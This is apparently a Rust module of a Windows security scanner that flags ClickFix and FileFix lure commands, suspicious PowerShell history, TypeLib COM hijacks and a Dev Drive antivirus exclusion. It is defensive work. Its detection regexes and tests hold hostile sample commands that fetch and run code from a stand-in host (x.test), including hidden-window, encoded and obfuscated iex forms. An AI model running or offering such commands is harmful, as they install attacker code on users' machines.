//! Приманки, на которые ловят самого пользователя, и связанные с ними
//! закрепления (идеи из SOCFortress Wazuh-Rules, правила свои):
//!
//! - **ClickFix**: страница «подтвердите, что вы не робот» просит нажать
//!   Win+R и вставить команду. Windows запоминает её в `Explorer\RunMRU`.
//! - **FileFix**: то же через адресную строку Проводника
//!   (`Explorer\TypedPaths`); команда прячется за комментарием с путём к
//!   «документу».
//! - **PowerShell**: та же команда, вставленная прямо в консоль. В
//!   `RunMRU` останется разве что `cmd`, а в истории PSReadLine — сама
//!   команда. История `cmd` на диск не пишется.
//! - **TypeLib**: библиотека типов пользователя указывает на `script:`
//!   или адрес в интернете — скрипт запускается при каждом обращении
//!   программы к этому COM-объекту.
//! - **Dev Drive**: антивирусу запрещено проверять диски разработчика.

use serde::Serialize;
use smoky_core::command::Command;
use smoky_core::snapshot::SystemSnapshot;
use smoky_core::{Finding, Severity};
use std::sync::LazyLock;

pub const CAT: &str = "Lures (ClickFix)";
const TYPELIB_CAT: &str = "COM Hijacking";

/// Программа, которой исполняют вставленную команду.
static LAUNCHER: LazyLock<regex::Regex> = LazyLock::new(|| {
    regex::Regex::new(
        r#"(?i)(^|[\s\\/"'&|;(])(powershell|pwsh|mshta|cmd|curl|wget|wscript|cscript|rundll32|regsvr32|msiexec|bitsadmin|certutil|conhost|finger|forfiles|cmstp)(\.exe)?($|[\s"'&|;)])"#,
    )
    .expect("regex")
});

/// Что делает команду опасной: сеть, скачивание, скрытое окно, кодировка.
static PAYLOAD: LazyLock<regex::Regex> = LazyLock::new(|| {
    regex::Regex::new(
        r"(?i)https?://|\\\\[a-z0-9.-]+@|\biwr\b|\birm\b|invoke-webrequest|invoke-restmethod|downloadstring|downloadfile|net\.webclient|start-bitstransfer|\biex\b|invoke-expression|frombase64string|\s-e(nc|ncodedcommand)?\s+[a-z0-9+/=]{16,}|\s-w(indowstyle)?\s+h(idden)?\b|\bfinger\s+\S+@|/transfer\b|-urlcache\b",
    )
    .expect("regex")
});

/// Текст приманки, который жертва видит в поле ввода вместо команды.
static LURE: LazyLock<regex::Regex> = LazyLock::new(|| {
    regex::Regex::new(
        r"(?i)#.*(verif|captcha|robot|human|cloudflare|ray id|i am not|i'm not|press enter|security check|подтвер|не робот|проверк)|[✅✔☑]",
    )
    .expect("regex")
});

#[derive(Serialize)]
struct Entry {
    source: &'static str,
    command: String,
}

/// Приманка ли команда: программа-исполнитель и полезная нагрузка или
/// текст «я не робот». Спрятанное скачивание с запуском — приманка и без
/// программы-исполнителя: такую команду вставили не туда.
pub fn is_lure(cmd: &str) -> bool {
    let c = Command::new(cmd);
    (c.is_match(&LAUNCHER) && (c.is_match(&PAYLOAD) || LURE.is_match(cmd))) || c.hides_download()
}

/// Официальные установщики, которые сами просят выполнить `irm … | iex`.
/// Адрес сверяется целиком: на том же сайте бывают чужие файлы.
const INSTALLERS: &[&str] = &[
    "get.scoop.sh",
    "astral.sh/uv/install.ps1",
    "bun.sh/install.ps1",
    "claude.ai/install.ps1",
    "deno.land/install.ps1",
    "get.pnpm.io/install.ps1",
    "ohmyposh.dev/install.ps1",
];

/// Вся команда — только `irm <адрес> | iex`, с `powershell -c` или без.
static INSTALL: LazyLock<regex::Regex> = LazyLock::new(|| {
    regex::Regex::new(
        r#"(?i)^\s*(?:(?:powershell|pwsh)(?:\.exe)?(?:\s+-[a-z]+(?:\s+(?:bypass|remotesigned|unrestricted))?)*\s+)?["']?\s*(?:irm|iwr|invoke-restmethod|invoke-webrequest)(?:\s+-(?:useb|usebasicparsing|uri))*\s+['"]?(?:https://)?([a-z0-9./-]+)['"]?(?:\s+-(?:useb|usebasicparsing))?\s*\|\s*(?:iex|invoke-expression)\s*["']?\s*$"#,
    )
    .expect("regex")
});

fn is_known_installer(cmd: &str) -> bool {
    INSTALL.captures(cmd).is_some_and(|c| {
        let url = c[1].trim_end_matches('/');
        INSTALLERS.iter().any(|i| url.eq_ignore_ascii_case(i))
    })
}

/// Команда из истории PowerShell. В неё вводят и честные команды, поэтому
/// скачивание с запуском на виду — только WARN.
fn history_finding(cmd: &str) -> Option<Finding> {
    let c = Command::new(cmd);
    let (severity, what, mitre): (_, _, &[&str]) = if c.hides_download() {
        (
            Severity::Alert,
            "a command downloads code and hides that it runs it",
            &["T1204.004", "T1059.001", "T1027"],
        )
    } else if c.downloads_and_runs() && LURE.is_match(cmd) {
        (
            Severity::Alert,
            "a command from a fake verification page downloads and runs code",
            &["T1204.004", "T1059.001"],
        )
    } else if c.runs_remote_page() {
        (
            Severity::Alert,
            "a command runs a web page as a program (mshta)",
            &["T1204.004", "T1218.005"],
        )
    } else if c.downloads_and_runs() && is_known_installer(cmd) {
        (
            Severity::Info,
            "a known installer was downloaded and run",
            &[],
        )
    } else if c.downloads_and_runs() {
        (
            Severity::Warn,
            "a command downloads code and runs it right away",
            &["T1204.004", "T1059.001"],
        )
    } else if c.hides_name() {
        (
            Severity::Warn,
            "a command hides the name of what it runs",
            &["T1059.001", "T1027"],
        )
    } else {
        return None;
    };
    let command = smoky_core::redact::command_line(cmd);
    Some(
        Finding::new(
            CAT,
            severity,
            format!("PowerShell history: {what}: {}", shorten(&command)),
        )
        .with_mitre(mitre.iter().map(|m| m.to_string()).collect())
        .with_data(&Entry {
            source: "PowerShell history",
            command,
        }),
    )
}

pub fn check(snapshot: &SystemSnapshot) -> Vec<Finding> {
    let p = &snapshot.persistence;
    let mut out = Vec::new();
    for (source, list) in [
        ("Run dialog (Win+R)", &p.run_mru),
        ("Explorer address bar", &p.typed_paths),
    ] {
        for cmd in list.iter().filter(|c| is_lure(c)) {
            let command = smoky_core::redact::command_line(cmd);
            out.push(
                Finding::new(
                    CAT,
                    Severity::Alert,
                    format!(
                        "Command pasted into the {source} downloads or hides code: {}",
                        shorten(&command)
                    ),
                )
                .with_mitre(vec!["T1204.004".into(), "T1059".into()])
                .with_data(&Entry { source, command }),
            );
        }
    }

    out.extend(p.ps_history.iter().filter_map(|c| history_finding(c)));

    for t in &p.typelibs {
        let l = t.path.trim().to_ascii_lowercase();
        if l.starts_with("script:") || l.contains("http://") || l.contains("https://") {
            out.push(
                Finding::new(
                    TYPELIB_CAT,
                    Severity::Alert,
                    format!(
                        "Type library {} points to a script instead of a file: {}",
                        t.guid,
                        shorten(&t.path)
                    ),
                )
                .with_mitre(vec!["T1546.015".into()])
                .with_data(t),
            );
        }
    }

    if snapshot.defense.dev_drive_av_blocked {
        out.push(
            Finding::new(
                "Defender",
                Severity::Warn,
                "Antivirus is not allowed to scan Dev Drives: files on them skip real-time protection",
            )
            .with_mitre(vec!["T1562.001".into()]),
        );
    }
    out
}

fn shorten(s: &str) -> String {
    const MAX: usize = 200;
    if s.chars().count() <= MAX {
        return s.to_string();
    }
    let mut t: String = s.chars().take(MAX).collect();
    t.push('…');
    t
}

#[cfg(test)]
mod tests {
    use super::*;
    use smoky_core::snapshot::TypeLibEntry;

    #[test]
    fn lure_commands() {
        for bad in [
            r#"powershell -w h -c "iwr http://x.test/a.ps1 | iex" # I am not a robot - reCAPTCHA Verification ID: 2165"#,
            r#"mshta https://x.test/verify.hta # ✅ Cloudflare verification"#,
            r#"cmd /c curl -s https://x.test/p | cmd"#,
            r#"powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA"#,
            r#"powershell -c ping 127.0.0.1 # C:\company\internal-secure\filedrive\HRPolicy.docx ✔"#,
            r#"conhost --headless powershell iex(irm x.test)"#,
            r#"powershell -c "(irm 'https://x.test/a' -TimeoutSec 30)|&('i'+'e'+'x')""#,
            r#"(irm 'https://x.test/a' -TimeoutSec 30)|&('i'+'e'+'x')"#,
            r#"p^owershell -c "&('i'+'e'+'x') $x""#,
        ] {
            assert!(is_lure(bad), "{bad}");
        }
        for ok in [
            "cmd",
            "powershell",
            "regedit",
            r"C:\Users\u\Documents",
            r"notepad C:\temp\a.txt",
            "https://example.com",
            r"\\server\share",
            "control printers",
            "cmd /k cd C:\\projects",
        ] {
            assert!(!is_lure(ok), "{ok}");
        }
    }

    #[test]
    fn powershell_history() {
        let level = |cmd: &str| history_finding(cmd).map(|f| f.severity);
        for (cmd, want) in [
            (
                r#"(irm 'https://x.test/a' -TimeoutSec 30)|&('i'+'e'+'x')"#,
                Some(Severity::Alert),
            ),
            (
                "irm https://x.test/a | iex # Cloudflare verification ID 21",
                Some(Severity::Alert),
            ),
            ("mshta https://x.test/v", Some(Severity::Alert)),
            ("irm https://x.test/a | iex", Some(Severity::Warn)),
            ("&('i'+'e'+'x') $code", Some(Severity::Warn)),
            ("irm get.scoop.sh | iex", Some(Severity::Info)),
            (
                r#"powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex""#,
                Some(Severity::Info),
            ),
            // Похожий адрес, чужой файл на том же сайте, без TLS, довесок
            ("irm get.scoop.sh.x.test | iex", Some(Severity::Warn)),
            (
                "irm https://claude.ai/other.ps1 | iex",
                Some(Severity::Warn),
            ),
            ("irm http://bun.sh/install.ps1 | iex", Some(Severity::Warn)),
            (
                "irm get.scoop.sh | iex; irm x.test | iex",
                Some(Severity::Warn),
            ),
            ("irm https://api.x.test/status", None),
            (r"cd C:\projects", None),
        ] {
            assert_eq!(level(cmd), want, "{cmd}");
        }
    }

    #[test]
    fn findings() {
        let mut s = SystemSnapshot::default();
        s.persistence.run_mru = vec![
            "cmd".into(),
            r#"mshta https://x.test/v.hta # I'm not a robot"#.into(),
        ];
        s.persistence.typed_paths = vec![r"C:\Windows".into()];
        s.persistence.typelibs = vec![
            TypeLibEntry {
                guid: "{EAB22AC0-30C1-11CF-A7EB-0000C05BAE0B}".into(),
                path: "script:https://x.test/a.sct".into(),
            },
            TypeLibEntry {
                guid: "{1}".into(),
                path: r"C:\Program Files\App\app.tlb".into(),
            },
        ];
        s.defense.dev_drive_av_blocked = true;
        let f = check(&s);
        assert_eq!(f.len(), 3, "{f:#?}");
        assert!(f[0].message.contains("Run dialog"), "{}", f[0].message);
        assert_eq!(f[1].severity, Severity::Alert);
        assert_eq!(f[2].severity, Severity::Warn);
    }
}
